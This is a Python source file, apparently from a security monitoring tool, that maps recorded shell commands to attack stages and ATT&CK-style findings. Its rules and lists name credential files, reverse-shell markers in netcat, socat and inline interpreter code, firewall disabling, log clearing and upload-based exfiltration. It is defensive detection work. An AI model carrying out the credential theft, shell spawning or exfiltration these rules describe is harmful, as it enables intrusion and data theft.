"""What a command does, read from the command itself.

The rule tables of the analysis layer. Each recorded line has already been
turned into simple commands (``shell_parse``); this decides what each one is
evidence of. A rule looks at the program in command position and its
arguments, never at a word that merely occurs in the text, so a comment, an
``echo`` or a file name that happens to contain ``nmap`` is not a finding.

A finding carries the furthest stage it supports on the pipeline's four-class
scale, plus the tool/category/intent labels the console already shows. Its
key is what the ATT&CK mapper looks techniques up by (``mitre_mapper``).
"""

from __future__ import annotations

import re
from dataclasses import dataclass, replace
from typing import Callable, Dict, Iterable, List, Optional

from app.ai.common_hosts import is_service
from app.ai.shell_parse import INTERPRETERS, SHELLS, Command

BENIGN = "benign"
RECON = "reconnaissance"
EXPLOIT = "exploitation"
EXFIL = "exfiltration"

STAGE_RANK = {BENIGN: 0, RECON: 1, EXPLOIT: 2, EXFIL: 3}


@dataclass(frozen=True)
class Finding:
    key: str
    stage: str
    #: Labels kept for the console and the exports: the tool name and its
    #: category, and the intent the action serves.
    tool: str = ""
    tool_category: str = ""
    intent: str = ""
    #: An offensive framework whose use alone raises the severity.
    critical: bool = False
    #: Something an administrator also does on an ordinary day: restarting a
    #: machine, copying a backup, running a script of their own. It says what
    #: a session did, and does not by itself say that it was an attack.
    everyday: bool = False


F = Finding


def everyday(finding: Finding) -> Finding:
    """The same finding, for a form of it that is routine."""
    return replace(finding, everyday=True)

# -- findings ---------------------------------------------------------------
# Discovery: the session only looked.
SYSTEM_INFO = F("system_info", RECON, "enum_linux", "reconnaissance", "reconnaissance")
USER_DISCOVERY = F("user_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
ACCOUNT_DISCOVERY = F("account_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
GROUP_DISCOVERY = F("group_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
NETWORK_CONFIG = F("network_config", RECON, "enum_linux", "reconnaissance", "reconnaissance")
NETWORK_CONNECTIONS = F("network_connections", RECON, "enum_linux", "reconnaissance", "reconnaissance")
PROCESS_DISCOVERY = F("process_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
SERVICE_DISCOVERY = F("service_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
FILE_DISCOVERY = F("file_discovery", RECON, "", "", "reconnaissance")
SCHEDULED_TASK_DISCOVERY = F("scheduled_task_discovery", RECON, "", "", "reconnaissance")
SOFTWARE_DISCOVERY = F("software_discovery", RECON, "enum_linux", "reconnaissance", "reconnaissance")
SHELL_HISTORY_READ = F("shell_history_read", RECON, "", "", "reconnaissance")
SUDO_LIST = F("sudo_list", RECON, "enum_linux", "reconnaissance", "privilege_escalation")
SUDO_EXEC = F("sudo_exec", RECON, "", "", "privilege_escalation")
SUID_SEARCH = F("suid_search", RECON, "", "", "privilege_escalation")
CREDENTIAL_SEARCH = F("credential_search", RECON, "", "", "credential_harvesting")
WINDOWS_SYSTEM_INFO = F("windows_system_info", RECON, "enum_windows", "reconnaissance", "reconnaissance")
WINDOWS_ACCOUNT_DISCOVERY = F("windows_account_discovery", RECON, "enum_windows", "reconnaissance", "reconnaissance")
WINDOWS_GROUP_DISCOVERY = F("windows_group_discovery", RECON, "enum_windows", "reconnaissance", "reconnaissance")
WINDOWS_NETWORK_CONFIG = F("windows_network_config", RECON, "enum_windows", "reconnaissance", "reconnaissance")
PORT_SCAN = F("port_scan", RECON, "nmap", "scanner", "reconnaissance")
DIR_ENUM_TOOL = F("dir_enum_tool", RECON, "gobuster", "directory_enum", "reconnaissance")
VULN_SCAN_TOOL = F("vuln_scan_tool", RECON, "nikto", "vulnerability_scanner", "reconnaissance")
NETWORK_SNIFF = F("network_sniff", RECON, "", "", "reconnaissance")
IOT_BOT_PROBE = F("iot_bot_probe", RECON, "busybox_bot", "iot_botnet", "botnet")

# Marked for the analyst, without moving the category on their own.
REMOTE_FETCH = F("remote_fetch", BENIGN)
NETCAT = F("netcat", BENIGN, "netcat", "network_utility")
DECODE = F("decode", BENIGN)
INTERPRETER_INLINE = F("interpreter_inline", BENIGN)
NAMED_PIPE = F("named_pipe", BENIGN)

# Gaining, extending or keeping control.
DOWNLOAD = F("download", EXPLOIT, "wget_curl", "file_download", everyday=True)
#: A file pushed down the connection the command came over.
FILE_RECEIVE = F("file_receive", EXPLOIT, "", "file_download", everyday=True)
DOWNLOAD_EXECUTE = F("download_execute", EXPLOIT, "wget_curl", "file_download")
IOT_BOT_DOWNLOAD = F("iot_bot_download", EXPLOIT, "busybox_bot", "iot_botnet", "botnet")
DECODE_EXECUTE = F("decode_execute", EXPLOIT)
PIPE_TO_SHELL = F("pipe_to_shell", EXPLOIT)
RUN_DROPPED_FILE = F("run_dropped_file", EXPLOIT, everyday=True)
MAKE_EXECUTABLE = F("make_executable", EXPLOIT, "chmod_chown", "privilege_modification", everyday=True)
SETUID = F("setuid", EXPLOIT, "chmod_chown", "privilege_modification", "privilege_escalation")
IMMUTABLE_FLAG = F("immutable_flag", EXPLOIT, "persistence", "persistence", "persistence")
REVERSE_SHELL = F("reverse_shell", EXPLOIT, "reverse_shell", "reverse_shell")
NETCAT_LISTEN = F("netcat_listen", EXPLOIT, "netcat", "network_utility")
CRON_PERSIST = F("cron_persist", EXPLOIT, "persistence", "persistence", "persistence")
SERVICE_PERSIST = F("service_persist", EXPLOIT, "persistence", "persistence", "persistence")
BOOT_PERSIST = F("boot_persist", EXPLOIT, "persistence", "persistence", "persistence")
SHELL_PROFILE_PERSIST = F("shell_profile_persist", EXPLOIT, "persistence", "persistence", "persistence")
SSH_KEY_PERSIST = F("ssh_key_persist", EXPLOIT, "persistence", "persistence", "persistence")
PRELOAD_HIJACK = F("preload_hijack", EXPLOIT, "persistence", "persistence", "persistence")
ACCOUNT_CREATE = F("account_create", EXPLOIT, "", "", "persistence")
ACCOUNT_MODIFY = F("account_modify", EXPLOIT, "", "", "persistence")
SWITCH_USER = F("switch_user", EXPLOIT, "", "", "privilege_escalation", everyday=True)
PRIVESC_EXPLOIT = F("privesc_exploit", EXPLOIT, "", "", "privilege_escalation")
CREDENTIAL_DUMP = F("credential_dump", EXPLOIT, "", "", "credential_harvesting")
PRIVATE_KEY_READ = F("private_key_read", EXPLOIT, "", "", "credential_harvesting")
CREDENTIAL_FILE_READ = F("credential_file_read", EXPLOIT, "", "", "credential_harvesting")
MIMIKATZ = F("mimikatz", EXPLOIT, "mimikatz", "credential_theft", "credential_harvesting", critical=True)
PASSWORD_CRACKING = F("password_cracking", EXPLOIT, "hashcat", "password_cracker", "credential_harvesting")
PASSWORD_ATTACK_TOOL = F("password_attack_tool", EXPLOIT, "hydra", "password_cracker", "lateral_movement")
METASPLOIT = F("metasploit", EXPLOIT, "metasploit", "exploitation_framework", critical=True)
C2_FRAMEWORK = F("c2_framework", EXPLOIT, "cobalt_strike", "c2_framework", "botnet", critical=True)
EMPIRE = F("empire", EXPLOIT, "empire", "c2_framework", "botnet", critical=True)
SQLMAP = F("sqlmap", EXPLOIT, "sqlmap", "sql_injection")
REMOTE_LOGIN = F("remote_login", EXPLOIT, "lateral_movement", "lateral_movement", "lateral_movement", everyday=True)
REMOTE_DESKTOP = F("remote_desktop", EXPLOIT, "lateral_movement", "lateral_movement", "lateral_movement")
SMB_ACCESS = F("smb_access", EXPLOIT, "lateral_movement", "lateral_movement", "lateral_movement")
REMOTE_EXEC = F("remote_exec", EXPLOIT, "lateral_movement", "lateral_movement", "lateral_movement")
TUNNEL = F("tunnel", EXPLOIT, "lateral_movement", "lateral_movement", "lateral_movement", everyday=True)
HISTORY_EVASION = F("history_evasion", EXPLOIT, "", "", "defense_evasion")
LOG_CLEAR = F("log_clear", EXPLOIT, "", "", "defense_evasion")
TIMESTOMP = F("timestomp", EXPLOIT, "", "", "defense_evasion")
FIREWALL_DISABLE = F("firewall_disable", EXPLOIT, "", "", "defense_evasion")
DEFENCE_DISABLE = F("defence_disable", EXPLOIT, "", "", "defense_evasion")
FILE_DELETION = F("file_deletion", EXPLOIT, "", "", "defense_evasion")
PROCESS_KILL = F("process_kill", EXPLOIT, "", "", "impact", everyday=True)
SYSTEM_SHUTDOWN = F("system_shutdown", EXPLOIT, "", "", "impact", everyday=True)
SERVICE_STOP = F("service_stop", EXPLOIT, "", "", "impact", everyday=True)
DATA_DESTRUCTION = F("data_destruction", EXPLOIT, "", "", "impact")
ENCRYPT_FILES = F("encrypt_files", EXPLOIT, "", "", "ransomware")
DENIAL_OF_SERVICE = F("denial_of_service", EXPLOIT, "", "", "denial_of_service")
DEFACEMENT = F("defacement", EXPLOIT, "", "", "defacement")
CRYPTOMINER = F("cryptominer", EXPLOIT, "cryptominer", "cryptomining", "cryptomining")
DB_DUMP = F("db_dump", EXPLOIT, "", "", "collection", everyday=True)
FTP_SITE_EXEC = F("ftp_site_exec", EXPLOIT)
SSHD_CONFIG = F("sshd_config", EXPLOIT, "", "", "persistence")
KERNEL_MODULE = F("kernel_module", EXPLOIT, "persistence", "persistence", "persistence")
RENAME_UTILITY = F("rename_utility", EXPLOIT, "", "", "defense_evasion")
CONTAINER_ESCAPE = F("container_escape", EXPLOIT, "", "", "privilege_escalation")

# Data leaving for another system.
EXFIL_UPLOAD = F("exfil_upload", EXFIL, "data_exfil", "exfiltration", "data_exfiltration")
EXFIL_NETCAT = F("exfil_netcat", EXFIL, "data_exfil", "exfiltration", "data_exfiltration")
EXFIL_COPY = F("exfil_copy", EXFIL, "data_exfil", "exfiltration", "data_exfiltration", everyday=True)


# -- helpers ----------------------------------------------------------------

_URL_SCHEMES = ("http://", "https://", "ftp://", "tftp://")
#: ``user@host:path`` or ``host:path``, the remote side of scp and rsync.
_REMOTE_SPEC = re.compile(r"(?:[\w.\-]{1,64}@)?[\w.\-]{1,255}:(?!//)[^\s]{0,512}")
_OCTAL_MODE = re.compile(r"[0-7]{3,4}")
_SYMBOLIC_EXEC = re.compile(r"[ugoa]{0,4}[+=][rwst]{0,4}x")
_SYMBOLIC_SETID = re.compile(r"[ugoa]{0,4}[+=][rwx]{0,3}s")

_FILE_READERS = frozenset({
    "cat", "head", "tail", "less", "more", "strings", "tac", "nl", "xxd", "od",
    "hexdump", "base64", "grep", "egrep", "awk", "sed", "cut", "sort", "cp",
    "dd", "tar", "zip", "gzip", "bzip2", "xz", "7z", "mysqldump", "pg_dump",
    "mongodump", "find",
})
_SECURITY_SERVICES = frozenset({
    "auditd", "apparmor", "selinux", "fail2ban", "rsyslog", "syslog",
    "syslog-ng", "crowdsec", "clamav", "clamav-daemon", "ossec", "wazuh-agent",
    "falco", "aide", "osqueryd", "sysmon",
})
_FIREWALL_SERVICES = frozenset({"firewalld", "ufw", "iptables", "nftables", "ip6tables", "susefirewall2", "resusefirewall2"})
#: Where the system keeps its own programs. Anything run by its path from
#: elsewhere was put there.
_PROGRAM_DIRS = ("/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/usr/local/bin/", "/usr/local/sbin/", "/usr/lib/",
                 "/usr/libexec/", "/lib/", "/etc/init.d/", "/snap/", "/opt/", "/usr/games/")
_VERSION_FLAGS = frozenset({"--version", "-version", "--help", "-V"})
_TEMP_DIRS = ("/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/")


def _has_flag(args: Iterable[str], *flags: str) -> bool:
    """Whether any of the flags is present, alone or inside a short bundle."""
    for arg in args:
        if arg in flags:
            return True
        if arg.startswith("-") and not arg.startswith("--"):
            if any(len(flag) == 2 and flag[1] in arg[1:] for flag in flags if flag.startswith("-")):
                return True
    return False


def _urls(args: Iterable[str]) -> List[str]:
    return [a for a in args if a.lower().startswith(_URL_SCHEMES)]


def _is_remote(spec: str) -> bool:
    return not spec.startswith(("/", "./", "-")) and bool(_REMOTE_SPEC.fullmatch(spec))


def read_target(path: str) -> Optional[Finding]:
    """What reading this path is evidence of, if anything."""
    p = path.lower()
    name = p.rsplit("/", 1)[-1]
    if name.endswith(".pub"):
        # The public half of a key, made to be handed out.
        return None
    if p in ("/etc/shadow", "/etc/gshadow", "/etc/master.passwd", "/etc/security/opasswd"):
        return CREDENTIAL_DUMP
    if name in ("id_rsa", "id_dsa", "id_ecdsa", "id_ed25519") or "/.ssh/id_" in p or name.endswith((".pem", ".ppk")):
        return PRIVATE_KEY_READ
    if (
        name in (".git-credentials", ".netrc", ".pgpass", ".my.cnf", "wp-config.php", ".env",
                 ".htpasswd", "credentials.json", "credentials.xml", "credentials")
        or p.endswith(("/.aws/credentials", "/.docker/config.json", "/.kube/config"))
        or name.endswith(".kdbx")
        or re.fullmatch(r"passwords?\.(?:txt|db|lst|csv)", name)
    ):
        return CREDENTIAL_FILE_READ
    if name in (".bash_history", ".zsh_history", ".mysql_history", ".sh_history", ".history"):
        return SHELL_HISTORY_READ
    if p in ("/etc/passwd", "/etc/group"):
        return ACCOUNT_DISCOVERY
    if p in ("/proc/net/tcp", "/proc/net/tcp6", "/proc/net/udp", "/proc/net/arp", "/proc/net/dev", "/proc/net/route"):
        return NETWORK_CONNECTIONS if "tcp" in p or "udp" in p else NETWORK_CONFIG
    if re.fullmatch(r"/proc/(?:\d+|\*|self)/(?:cmdline|exe|maps|status|comm|environ)", p):
        return PROCESS_DISCOVERY
    if p in ("/etc/issue", "/etc/os-release", "/etc/hostname", "/proc/version", "/proc/cpuinfo",
             "/proc/meminfo", "/etc/lsb-release", "/proc/mounts", "/proc/self/mounts", "/proc/uptime", "/proc/stat",
             "/proc/loadavg", "/proc/partitions", "/proc/filesystems", "/proc/1/cgroup", "/proc/self/cgroup") or (p.startswith("/etc/") and p.endswith("-release")):
        return SYSTEM_INFO
    if p in ("/etc/hosts", "/etc/resolv.conf", "/etc/network/interfaces"):
        return NETWORK_CONFIG
    if p == "/etc/crontab" or p.startswith(("/etc/cron", "/var/spool/cron")):
        return SCHEDULED_TASK_DISCOVERY
    if p == "/etc/sudoers" or p.startswith("/etc/sudoers.d"):
        return SUDO_LIST
    if p.endswith(("/.ssh/authorized_keys", "/.ssh/known_hosts", "/.ssh/config")) or p.endswith("/.ssh"):
        return FILE_DISCOVERY
    return None


def write_target(path: str) -> Optional[Finding]:
    """What writing to this path is evidence of, if anything."""
    p = path.lower()
    name = p.rsplit("/", 1)[-1]
    if name == "authorized_keys" or name == "authorized_keys2":
        return SSH_KEY_PERSIST
    if p == "/etc/crontab" or p.startswith(("/etc/cron", "/var/spool/cron")):
        return CRON_PERSIST
    if name == "rc.local" or p.startswith(("/etc/init.d/", "/etc/rc")):
        return BOOT_PERSIST
    if p.startswith(("/etc/systemd/system/", "/lib/systemd/system/", "/usr/lib/systemd/system/")):
        return SERVICE_PERSIST
    if name in (".bashrc", ".bash_profile", ".profile", ".zshrc", ".bash_login") or p == "/etc/profile" \
            or p.startswith("/etc/profile.d/"):
        return SHELL_PROFILE_PERSIST
    if p == "/etc/ld.so.preload":
        return PRELOAD_HIJACK
    if p in ("/etc/passwd", "/etc/shadow", "/etc/sudoers") or p.startswith("/etc/sudoers.d/"):
        return ACCOUNT_MODIFY
    if name in (".bash_history", ".zsh_history"):
        return HISTORY_EVASION
    if p.startswith("/var/log/"):
        return LOG_CLEAR
    if p == "/etc/ssh/sshd_config" or p.startswith("/etc/ssh/sshd_config.d/"):
        return SSHD_CONFIG
    if p.startswith(("/var/www/", "/usr/share/nginx/", "/srv/www/")) and name.startswith("index."):
        return DEFACEMENT
    return None


def _paths(args: Iterable[str]) -> List[str]:
    """Arguments that name a file by path. A bare word is not one: the first
    operand of grep is a pattern, and "id_rsa" there is not a key being read."""
    return [a for a in args if not a.startswith("-") and (a.startswith((".", "~/")) or "/" in a)]


def _expand_home(path: str) -> str:
    # "~/.ssh/id_rsa" and "$HOME/.ssh/id_rsa" name the same kind of file.
    return "/home/user" + path[1:] if path.startswith("~/") else path


# -- command handlers -------------------------------------------------------
# Each takes the command and returns the findings it supports.

_HOST = re.compile(r"^(?:[a-z][a-z0-9+.-]*://)?(?:[^@/\s]*@)?(\[[0-9a-f:]+\]|[^:/?#\s]+)", re.IGNORECASE)


def _only_well_known(operands: Iterable[str]) -> bool:
    """Whether everything fetched is from here or from a site everybody uses.

    ``wget google.com`` asks whether there is a way out. It brings no tool.
    """
    hosts = [match[1].strip("[]") for match in map(_HOST.match, operands) if match]
    return bool(hosts) and all(is_service(host) or _LOCAL.fullmatch(host) for host in hosts)


_LOCAL = re.compile(r"localhost|127(?:\.\d{1,3}){3}|::1", re.IGNORECASE)


def _curl(cmd: Command) -> List[Finding]:
    args = cmd.args
    for position, arg in enumerate(args):
        value = args[position + 1] if position + 1 < len(args) else ""
        if arg in ("-T", "--upload-file"):
            return [EXFIL_UPLOAD]
        if arg in ("-F", "--form") and "@" in value:
            return [EXFIL_UPLOAD]
        if arg in ("-d", "--data", "--data-binary", "--data-raw", "--data-urlencode") and value.startswith("@"):
            return [EXFIL_UPLOAD]
        if arg.startswith("--upload-file=") or (arg.startswith(("--data-binary=@", "--data=@"))):
            return [EXFIL_UPLOAD]
    if not _urls(args) and not any("://" in a or "." in a for a in args if not a.startswith("-")):
        return []
    saves = _has_flag(args, "-o", "-O", "--output", "--remote-name", "-J")
    return [DOWNLOAD if saves and not _only_well_known(_urls(args)) else REMOTE_FETCH]


def _wget(cmd: Command) -> List[Finding]:
    args = cmd.args
    if any(a.startswith(("--post-file", "--body-file")) for a in args):
        return [EXFIL_UPLOAD]
    targets = [a for a in args if not a.startswith("-")]
    if not targets:
        return []
    # wget saves by default; "-O -" (also written "-qO-") prints instead.
    to_stdout = any(
        (a == "-O" and position + 1 < len(args) and args[position + 1] == "-")
        or (a.startswith("-") and not a.startswith("--") and a.endswith("O-"))
        or a == "--output-document=-"
        for position, a in enumerate(args)
    )
    if "--spider" in args or _only_well_known(a for a in targets if "." in a or "/" in a or a == "localhost"):
        return [REMOTE_FETCH]
    return [REMOTE_FETCH if to_stdout else DOWNLOAD]


def _tftp(cmd: Command) -> List[Finding]:
    args = [a.lower() for a in cmd.args]
    if _has_flag(args, "-p") or "put" in args:
        return [EXFIL_UPLOAD]
    if _has_flag(args, "-g") or "get" in args:
        return [DOWNLOAD]
    return []


def _copy_over_network(cmd: Command) -> List[Finding]:
    """scp and rsync: the direction decides between a download and exfiltration."""
    # What the far end of `scp file host:` runs here: -t receives, -f sends.
    if cmd.name == "scp" and _has_flag(cmd.args, "-t"):
        return [FILE_RECEIVE]
    if cmd.name == "scp" and _has_flag(cmd.args, "-f"):
        return [EXFIL_COPY]
    operands = [a for a in cmd.args if not a.startswith("-")]
    if len(operands) < 2:
        return []
    sources, destination = operands[:-1], operands[-1]
    if _is_remote(destination) and not any(_is_remote(s) for s in sources):
        secrets = [f for f in (read_target(_expand_home(s)) for s in sources[:8]) if f and f.stage == EXPLOIT]
        # A backup copied elsewhere is routine; the password file is not.
        return [replace(EXFIL_COPY, everyday=False), *secrets] if secrets else [EXFIL_COPY]
    if any(_is_remote(s) for s in sources) and not _is_remote(destination):
        return [DOWNLOAD]
    return []


def _chmod(cmd: Command) -> List[Finding]:
    modes = [a for a in cmd.args if not a.startswith("-") or _SYMBOLIC_EXEC.fullmatch(a.lstrip("-"))]
    if not modes:
        return []
    mode = modes[0]
    if _OCTAL_MODE.fullmatch(mode):
        if len(mode) == 4 and mode[0] in "2467":
            return [SETUID]
        return [MAKE_EXECUTABLE] if any(int(d) & 1 for d in mode[-3:]) else []
    if _SYMBOLIC_SETID.fullmatch(mode):
        return [SETUID]
    return [MAKE_EXECUTABLE] if _SYMBOLIC_EXEC.fullmatch(mode) else []


def _takes_input(cmd: Command) -> bool:
    """Whether a copying command reads what the client sends it.

    ``cat > /tmp/x`` with nothing to read and nothing piped in waits for its
    input to come down the connection.
    """
    if cmd.pipe_in or cmd.reads:
        return False
    operands = [a for a in cmd.args if not a.startswith("-") or a == "-"]
    if cmd.name == "cat":
        return bool(cmd.writes) and operands in ([], ["-"]) and "/dev/null" not in cmd.writes
    if cmd.name == "tee":
        return bool(operands)
    if cmd.name == "head":
        return bool(cmd.writes) and any(a.startswith("-c") for a in cmd.args) and len(operands) < 2
    if cmd.name == "dd":
        return any(a.startswith("of=") for a in cmd.args) and not any(a.startswith("if=") for a in cmd.args)
    if cmd.name == "tar":
        return bool(cmd.args) and "x" in cmd.args[0].lstrip("-") and operands[-1:] == ["-"]
    return False


def _copier(cmd: Command) -> List[Finding]:
    return [FILE_RECEIVE] if _takes_input(cmd) else []


def _kill(cmd: Command) -> List[Finding]:
    """Ending another program: usually a rival miner, or a monitor."""
    names = {a.lower() for a in cmd.args if not a.startswith("-")}
    if not names or _has_flag(cmd.args, "-l", "-0"):
        return []
    if names & _SECURITY_SERVICES:
        return [DEFENCE_DISABLE]
    return [PROCESS_KILL]


def _version_or_bare(cmd: Command) -> bool:
    """``wget`` alone, or ``curl --version``: asking whether it is there."""
    return not cmd.args and not cmd.pipe_in and not cmd.writes or bool(cmd.args) and set(cmd.args) <= _VERSION_FLAGS


def _type(cmd: Command) -> List[Finding]:
    return [SOFTWARE_DISCOVERY] if cmd.args else []


def _package_list(cmd: Command) -> List[Finding]:
    return [SOFTWARE_DISCOVERY] if any(re.match(r"-q|-l|-s|--list|--get-selections|list$", a) for a in cmd.args) else []


def _init_script(cmd: Command) -> List[Finding]:
    """``/etc/init.d/iptables stop``: the unit is the program's own name."""
    return _service_action(cmd.args[0].lower(), [cmd.name]) if cmd.args else []


def _chattr(cmd: Command) -> List[Finding]:
    return [IMMUTABLE_FLAG] if any(a.startswith(("+", "-")) and "i" in a for a in cmd.args) else []


def _crontab(cmd: Command) -> List[Finding]:
    args = cmd.args
    if _has_flag(args, "-l") and not _has_flag(args, "-e", "-r"):
        return [SCHEDULED_TASK_DISCOVERY]
    if _has_flag(args, "-e"):
        return [everyday(CRON_PERSIST)]
    # "-r", a file to install, "-" for stdin, or a bare "crontab" fed by a
    # pipe all change the table.
    if _has_flag(args, "-r") or any(not a.startswith("-") or a == "-" for a in args) or cmd.pipe_in:
        return [CRON_PERSIST]
    return []


def _service_action(action: str, units: List[str]) -> List[Finding]:
    names = {u.lower().removesuffix(".service") for u in units}
    if action == "enable":
        return [everyday(SERVICE_PERSIST)]
    if action in ("stop", "disable", "mask", "kill"):
        if names & _FIREWALL_SERVICES:
            return [FIREWALL_DISABLE]
        if names & _SECURITY_SERVICES:
            return [DEFENCE_DISABLE]
        return [SERVICE_STOP] if action in ("stop", "kill") else []
    if action in ("list-units", "list-unit-files", "status", "--status-all", "list"):
        return [SERVICE_DISCOVERY]
    return []


def _systemctl(cmd: Command) -> List[Finding]:
    operands = [a for a in cmd.args if not a.startswith("-")]
    if not operands:
        return [SERVICE_DISCOVERY]
    return _service_action(operands[0].lower(), operands[1:])


def _service(cmd: Command) -> List[Finding]:
    args = cmd.args
    if "--status-all" in args:
        return [SERVICE_DISCOVERY]
    operands = [a for a in args if not a.startswith("-")]
    if len(operands) >= 2:
        return _service_action(operands[1].lower(), operands[:1])
    return []


def _iptables(cmd: Command) -> List[Finding]:
    args = cmd.args
    if _has_flag(args, "-F", "-X", "--flush") or ("-P" in args and "ACCEPT" in args):
        return [FIREWALL_DISABLE]
    if _has_flag(args, "-L", "-S", "--list"):
        return [NETWORK_CONFIG]
    return []


def _ufw(cmd: Command) -> List[Finding]:
    return [FIREWALL_DISABLE] if "disable" in cmd.args or "reset" in cmd.args else []


def _setenforce(cmd: Command) -> List[Finding]:
    return [DEFENCE_DISABLE] if cmd.args[:1] in (["0"], ["permissive"], ["Permissive"]) else []


_SUDO_VALUE_OPTIONS = frozenset({"-u", "-g", "-h", "-p", "-C", "-r", "-t", "-U", "-D"})


def _sudo(cmd: Command) -> List[Finding]:
    # Only sudo's own options count: "sudo ls -l" lists a directory, it
    # does not list sudo rights.
    own: List[str] = []
    rest = list(cmd.args)
    while rest and rest[0].startswith("-"):
        option = rest.pop(0)
        own.append(option)
        if option in _SUDO_VALUE_OPTIONS and rest:
            rest.pop(0)
    if not own and not rest:
        return []
    if _has_flag(own, "-l", "--list", "-v", "-V"):
        return [SUDO_LIST]
    inner_name = rest[0].rsplit("/", 1)[-1] if rest else ""
    if (not rest and _has_flag(own, "-i", "-s")) or inner_name in SHELLS or inner_name == "su":
        return [SWITCH_USER]
    return [SUDO_EXEC] if rest else []


def _su(cmd: Command) -> List[Finding]:
    return [SWITCH_USER]


def _passwd(cmd: Command) -> List[Finding]:
    # A person types the new password when asked; a script pipes it in.
    return [ACCOUNT_MODIFY if cmd.pipe_in or cmd.reads else everyday(ACCOUNT_MODIFY)]


def _usermod(cmd: Command) -> List[Finding]:
    return [everyday(ACCOUNT_MODIFY)]


def _net(cmd: Command) -> List[Finding]:
    args = [a.lower() for a in cmd.args]
    if not args:
        return []
    if args[0] in ("user", "users"):
        return [ACCOUNT_CREATE] if "/add" in args else [WINDOWS_ACCOUNT_DISCOVERY]
    if args[0] in ("localgroup", "group"):
        return [ACCOUNT_MODIFY] if "/add" in args else [WINDOWS_GROUP_DISCOVERY]
    if args[0] in ("view", "share", "accounts", "config"):
        return [WINDOWS_SYSTEM_INFO]
    return []


def _ipconfig(cmd: Command) -> List[Finding]:
    return [WINDOWS_NETWORK_CONFIG]


def _ip(cmd: Command) -> List[Finding]:
    operands = [a for a in cmd.args if not a.startswith("-")]
    if operands and operands[0] in ("a", "addr", "address", "r", "route", "link", "l", "n", "neigh", "neighbor"):
        return [NETWORK_CONFIG]
    return []


def _ss(cmd: Command) -> List[Finding]:
    return [NETWORK_CONNECTIONS] if any(a.startswith("-") for a in cmd.args) else []


def _arp(cmd: Command) -> List[Finding]:
    return [NETWORK_CONFIG]


def _ssh(cmd: Command) -> List[Finding]:
    operands = [a for a in cmd.args if not a.startswith("-")]
    if _has_flag(cmd.args, "-V") and not operands:
        return []
    if _has_flag(cmd.args, "-D", "-L", "-R"):
        return [TUNNEL]
    return [REMOTE_LOGIN] if operands else []


def _netcat(cmd: Command) -> List[Finding]:
    args = cmd.args
    if _has_flag(args, "-e", "-c", "--exec", "--sh-exec"):
        return [NETCAT, REVERSE_SHELL]
    if _has_flag(args, "-z"):
        return [NETCAT, PORT_SCAN]
    if _has_flag(args, "-l", "--listen"):
        return [NETCAT_LISTEN]
    if any(r and r != "/dev/null" for r in cmd.reads):
        return [NETCAT, EXFIL_NETCAT]
    return [NETCAT]


def _socat(cmd: Command) -> List[Finding]:
    joined = " ".join(cmd.args).lower()
    if "exec:" in joined or "system:" in joined:
        return [NETCAT, REVERSE_SHELL]
    return [NETCAT]


def drop_path(path: str) -> bool:
    """Whether a file there is where droppers put theirs: a directory anyone
    can write to, or a name that does not show in a listing."""
    return path.startswith(_TEMP_DIRS) or path.startswith("/dev/") and path != _DESCRIPTOR \
        or path.rsplit("/", 1)[-1].startswith(".")


_DESCRIPTOR = "/dev/fd/63"


def _ran(path: str) -> Finding:
    return replace(RUN_DROPPED_FILE, everyday=False) if drop_path(path) else RUN_DROPPED_FILE


def _shell(cmd: Command) -> List[Finding]:
    """sh/bash given a script file to run."""
    scripts = [a for a in cmd.args if not a.startswith("-")]
    if scripts and not _has_flag(cmd.args, "-c"):
        return [_ran(scripts[0])]
    return []


_REVERSE_SHELL_CODE = re.compile(r"socket", re.IGNORECASE)
_SHELL_SPAWN_CODE = ("subprocess", "os.dup2", "pty.spawn", "/bin/sh", "/bin/bash", "exec(", "fsockopen", "proc_open")


def _interpreter(cmd: Command) -> List[Finding]:
    """python -c, perl -e, php -r: inline code is where a reverse shell hides."""
    args = cmd.args
    code = ""
    for position, arg in enumerate(args):
        if arg in ("-c", "-e", "-r", "-E") and position + 1 < len(args):
            code = args[position + 1]
            break
    if not code:
        scripts = [a for a in args if not a.startswith("-")]
        if "-m" in args:
            # "python3 -m venv venv" runs a module that came with Python.
            return []
        return [_ran(scripts[0])] if scripts and not _VERSION_FLAGS & set(args) else []
    lowered = code.lower()
    if ("socket" in lowered or "fsockopen" in lowered) and any(m in lowered for m in _SHELL_SPAWN_CODE):
        return [REVERSE_SHELL]
    if "b64decode" in lowered or "base64_decode" in lowered or "frombase64string" in lowered:
        return [DECODE_EXECUTE]
    if any(scheme in lowered for scheme in _URL_SCHEMES) or "urlopen" in lowered or "urlretrieve" in lowered:
        return [DOWNLOAD, INTERPRETER_INLINE]
    return [INTERPRETER_INLINE]


def _base64(cmd: Command) -> List[Finding]:
    return [DECODE] if _has_flag(cmd.args, "-d", "-D", "--decode") else []


def _openssl(cmd: Command) -> List[Finding]:
    args = cmd.args
    if not args:
        return []
    if args[0] == "enc" or args[0] in ("base64", "aes-256-cbc", "aes-128-cbc", "des3"):
        if _has_flag(args, "-d"):
            return [DECODE]
        # Encrypting a named file in place is the ransomware idiom; plain
        # "openssl enc -base64" in a pipe is only an encoding.
        if "-in" in args and args[0] != "base64" and "-base64" not in args[:2]:
            return [ENCRYPT_FILES]
    return []


def _gpg(cmd: Command) -> List[Finding]:
    return [everyday(ENCRYPT_FILES)] if _has_flag(cmd.args, "-c", "--symmetric") else []


def _rm(cmd: Command) -> List[Finding]:
    findings: List[Finding] = []
    recursive = _has_flag(cmd.args, "-r", "-R", "--recursive")
    for path in (a for a in cmd.args if not a.startswith("-")):
        p = path.lower()
        if recursive and (p in ("/", "/*", "/home", "/var", "/etc", "/usr") or "--no-preserve-root" in cmd.args):
            findings.append(DATA_DESTRUCTION)
        elif p.startswith("/var/log"):
            # Logs that were rotated away already are cleaned up for space.
            findings.append(everyday(LOG_CLEAR) if p.endswith((".gz", ".xz", ".1", ".old")) else LOG_CLEAR)
        elif p.rsplit("/", 1)[-1] in (".bash_history", ".zsh_history"):
            findings.append(HISTORY_EVASION)
        elif p in ("*", "./*", "$0") or p.endswith((".sh", "/*.sh")) or p in ("/tmp/*", "/var/tmp/*", "/dev/shm/*"):
            # Its own scripts, or everything where it was working.
            findings.append(FILE_DELETION)
    return _dedupe(findings)[:2]

